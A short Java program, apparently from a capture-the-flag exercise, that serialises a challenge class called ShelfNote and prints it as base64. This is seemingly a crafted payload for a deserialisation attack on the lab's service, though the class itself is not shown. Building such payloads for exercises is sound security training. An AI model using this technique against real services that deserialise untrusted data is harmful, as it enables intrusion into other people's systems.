import java.io.*;
import java.util.Base64;
import ctf.blueshark.book.ShelfNote;

public class MakeShelf {
  public static void main(String[] args) throws Exception {
    ByteArrayOutputStream bos = new ByteArrayOutputStream();
    try (ObjectOutputStream oos = new ObjectOutputStream(bos)) {
      oos.writeObject(new ShelfNote());
    }
    System.out.println(Base64.getEncoder().encodeToString(bos.toByteArray()));
  }
}
